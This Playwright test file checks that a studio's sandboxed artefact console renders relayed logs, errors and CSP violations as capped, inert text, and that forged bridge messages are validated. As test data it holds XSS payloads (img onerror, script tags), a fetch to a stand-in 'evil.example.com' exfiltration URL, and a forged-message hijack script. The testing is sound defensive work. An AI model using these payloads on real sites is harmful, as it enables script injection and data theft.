import { test, expect, Page } from '@playwright/test';
import { ALICE, APP_URL, BOB, CleanupTracker, EVE, createArtefactAPI, loginContext } from '../helpers/api';

const FRAME = 'iframe[data-testid="sandboxed-artefact-frame"]';
const MARK = 'PW_S1';
const XSS = `<img src=x onerror="window.__pwned=1;alert(1)">`;
const XSS_SCRIPT = `<script>window.__pwned=2</script>`;

const INDEX = `<!doctype html><html><head><meta charset="utf-8"></head>
<body><h1 id="m">CONSOLE</h1><div id="out">idle</div><script src="app.js"></script></body></html>`;

const NOISY_JS = `
console.log('${MARK} hello', { a: 1 }, [1, 2]);
console.warn('${MARK} warn');
console.error('${MARK} error ' + ${JSON.stringify(XSS)} + ${JSON.stringify(XSS_SCRIPT)});
console.log('${MARK} node', document.body);
console.log('${MARK} long ' + 'x'.repeat(5000));
setTimeout(() => {
  throw new Error('${MARK} uncaught');
}, 20);
setTimeout(() => {
  fetch('https://evil.example.com/${MARK}-exfil').catch(() => {});
}, 50);
setTimeout(() => {
  for (let i = 0; i < 500; i++) console.log('${MARK} flood ' + i);
  document.getElementById('out').textContent = 'done';
}, 300);
`;

const HIJACK_JS = `
const appOrigin = document.querySelector('script[data-oa-app-origin]').getAttribute('data-oa-app-origin');
const out = document.getElementById('out');
const ch = new MessageChannel();
const p = ch.port1;
p.onmessage = (ev) => {
  const d = ev.data || {};
  if (d.type === 'oa:bridge:ready') {
    p.postMessage({ type: 'oa:console', level: 'log', text: '${MARK} forged ' + ${JSON.stringify(XSS)} });
    p.postMessage({ type: 'oa:console', level: 'error', text: { html: '<b>${MARK} object</b>' } });
    p.postMessage({ type: 'oa:console', level: 'html', text: '${MARK} badlevel' });
    p.postMessage({ type: 'oa:console', level: 'log', text: '${MARK} extrakey', html: '<b>x</b>' });
    p.postMessage({ type: 'oa:console:dropped', count: -5 });
    p.postMessage({ type: 'oa:console:dropped', count: '7' });
    p.postMessage({ type: 'oa:console', level: 'log', text: '${MARK} big ' + 'y'.repeat(100000) });
    for (let i = 0; i < 300; i++) p.postMessage({ type: 'oa:console', level: 'log', text: '${MARK} hostflood ' + i });
    p.postMessage({ type: 'oa:rpc', id: 'r1', method: 'fetch', params: { url: '/api/v1/me' } });
  } else if (d.type === 'oa:rpc:res' && d.id === 'r1') {
    out.textContent = 'RPC:' + (d.ok ? 'ok' : d.error.code);
  }
};
p.start();
parent.postMessage({ type: 'oa:bridge:init' }, appOrigin, [ch.port2]);
`;

/** Fails the test if the relayed console text ever reaches the backend (HTTP or WebSocket). */
function watchBackendLeaks(page: Page): () => string[] {
  const leaks: string[] = [];
  page.on('request', (req) => {
    if (!req.url().startsWith(APP_URL)) return;
    if (`${req.url()} ${req.postData() || ''}`.includes(MARK)) leaks.push(`${req.method()} ${req.url()}`);
  });
  page.on('websocket', (ws) => {
    ws.on('framesent', (f) => {
      if (String(f.payload).includes(MARK)) leaks.push(`ws ${ws.url()}`);
    });
  });
  return () => leaks;
}

function watchDialogsAndErrors(page: Page): { dialogs: string[]; errors: string[] } {
  const dialogs: string[] = [];
  const errors: string[] = [];
  page.on('dialog', async (d) => {
    dialogs.push(`${d.type()}: ${d.message()}`);
    await d.dismiss();
  });
  page.on('pageerror', (err) => errors.push(err.message));
  return { dialogs, errors };
}

test.describe('24 — Studio console and CSP violation panel (S1)', () => {
  const tracker = new CleanupTracker();

  test.afterEach(async ({ context }) => {
    await tracker.cleanup(context);
  });

  test('console output, uncaught errors and CSP violations are relayed as capped text, never to the backend', async ({
    page,
    context,
    browser,
  }) => {
    const { dialogs, errors } = watchDialogsAndErrors(page);
    const leaks = watchBackendLeaks(page);
    await loginContext(context, ALICE);
    const art = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'PW console',
      files: [
        { path: 'index.html', mime_type: 'text/html', content: INDEX },
        { path: 'app.js', mime_type: 'application/javascript', content: NOISY_JS },
      ],
    });

    await page.goto(`${APP_URL}/edit/a/${art.id}`, { waitUntil: 'networkidle' });
    await expect(page.frameLocator(FRAME).locator('#out')).toHaveText('done', { timeout: 20_000 });
    await page.getByTestId('inspector-tab-console').click();
    const panel = page.getByTestId('console-panel');
    await expect(panel).toBeVisible();
    const entries = panel.getByTestId('console-entry');

    await expect(entries.filter({ hasText: `${MARK} hello {"a":1} [1,2]` })).toHaveCount(1);
    await expect(panel.locator('[data-testid="console-entry"][data-level="warn"]').filter({ hasText: `${MARK} warn` })).toHaveCount(1);
    const errEntry = panel.locator('[data-testid="console-entry"][data-level="error"]').filter({ hasText: `${MARK} error` });
    await expect(errEntry.getByTestId('console-text')).toHaveText(`${MARK} error ${XSS}<script>window.__pwned=2</script>`);
    await expect(entries.filter({ hasText: `${MARK} node [body]` })).toHaveCount(1);
    await expect(
      panel.locator('[data-testid="console-entry"][data-level="error"]').filter({ hasText: `Uncaught Error: ${MARK} uncaught` }),
    ).toHaveCount(1);

    const longText = await entries.filter({ hasText: `${MARK} long` }).getByTestId('console-text').textContent();
    expect(longText?.length ?? 0).toBeLessThanOrEqual(2049);
    expect(longText?.length ?? 0).toBeGreaterThan(2000);

    const csp = panel.locator('[data-testid="console-entry"][data-level="csp"]');
    await expect(csp.filter({ hasText: 'connect-src' }).filter({ hasText: 'evil.example.com' })).toHaveCount(1, { timeout: 10_000 });

    await expect(entries.filter({ hasText: 'dropped by the artefact runtime' })).toHaveCount(1, { timeout: 5_000 });
    expect(await entries.filter({ hasText: `${MARK} flood ` }).count()).toBeLessThanOrEqual(50);

    await page.getByTestId('console-filter-csp').click();
    await expect(entries.first()).toBeVisible();
    expect(await panel.locator('[data-testid="console-entry"]:not([data-level="csp"])').count()).toBe(0);
    await page.getByTestId('console-filter-all').click();
    await page.getByTestId('console-clear').click();
    await expect(panel.getByTestId('console-empty')).toBeVisible();

    await expect(page.locator('img[src="x"]')).toHaveCount(0);
    expect(await panel.locator('.console-text *').count()).toBe(0);
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    expect(dialogs).toEqual([]);
    expect(errors.filter((e) => !e.includes(MARK))).toEqual([]);
    expect(leaks()).toEqual([]);

    // Readers get the preview only: no console panel. Strangers get 404.
    const share = await context.request.put(`${APP_URL}/api/v1/artefacts/${art.id}/shares`, {
      data: { principal_type: 'user', principal: BOB.email, role: 'read' },
    });
    expect(share.status()).toBe(200);
    const bobCtx = await browser.newContext({ ignoreHTTPSErrors: true });
    await loginContext(bobCtx, BOB);
    const bobPage = await bobCtx.newPage();
    await bobPage.goto(`${APP_URL}/edit/a/${art.id}`, { waitUntil: 'networkidle' });
    await expect(bobPage.frameLocator(FRAME).locator('#m')).toHaveText('CONSOLE', { timeout: 20_000 });
    await expect(bobPage.getByTestId('inspector-tab-comments')).toBeVisible();
    await expect(bobPage.getByTestId('inspector-tab-console')).toHaveCount(0);
    await bobCtx.close();

    const eveCtx = await browser.newContext({ ignoreHTTPSErrors: true });
    await loginContext(eveCtx, EVE);
    expect((await eveCtx.request.get(`${APP_URL}/api/v1/artefacts/${art.id}`)).status()).toBe(404);
    await eveCtx.close();
  });

  test('forged relay messages on a hijacked bridge port are validated, capped and rendered inertly', async ({ page, context }) => {
    const { dialogs, errors } = watchDialogsAndErrors(page);
    const leaks = watchBackendLeaks(page);
    await loginContext(context, ALICE);
    const art = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'PW console forged',
      files: [
        { path: 'index.html', mime_type: 'text/html', content: INDEX },
        { path: 'app.js', mime_type: 'application/javascript', content: HIJACK_JS },
      ],
    });

    await page.goto(`${APP_URL}/edit/a/${art.id}`, { waitUntil: 'networkidle' });
    await expect(page.frameLocator(FRAME).locator('#out')).toHaveText('RPC:FORBIDDEN_METHOD', { timeout: 20_000 });
    await page.getByTestId('inspector-tab-console').click();
    const panel = page.getByTestId('console-panel');
    const entries = panel.getByTestId('console-entry');

    await expect(entries.filter({ hasText: `${MARK} forged` }).getByTestId('console-text')).toHaveText(`${MARK} forged ${XSS}`);
    await expect(entries.filter({ hasText: 'dropped by the studio' })).toHaveCount(1, { timeout: 5_000 });
    expect(await entries.filter({ hasText: `${MARK} hostflood ` }).count()).toBeLessThan(50);
    await expect(panel).not.toContainText(`${MARK} object`);
    await expect(panel).not.toContainText('[object Object]');
    await expect(panel).not.toContainText(`${MARK} badlevel`);
    await expect(panel).not.toContainText(`${MARK} extrakey`);
    await expect(panel).not.toContainText('dropped by the artefact runtime');
    const big = await entries.filter({ hasText: `${MARK} big` }).getByTestId('console-text').textContent();
    expect(big?.length ?? 0).toBeLessThanOrEqual(2049);

    await expect(page.locator('img[src="x"]')).toHaveCount(0);
    expect(await panel.locator('.console-text *').count()).toBe(0);
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    expect(dialogs).toEqual([]);
    expect(errors.filter((e) => !e.includes(MARK))).toEqual([]);
    expect(leaks()).toEqual([]);
  });
});
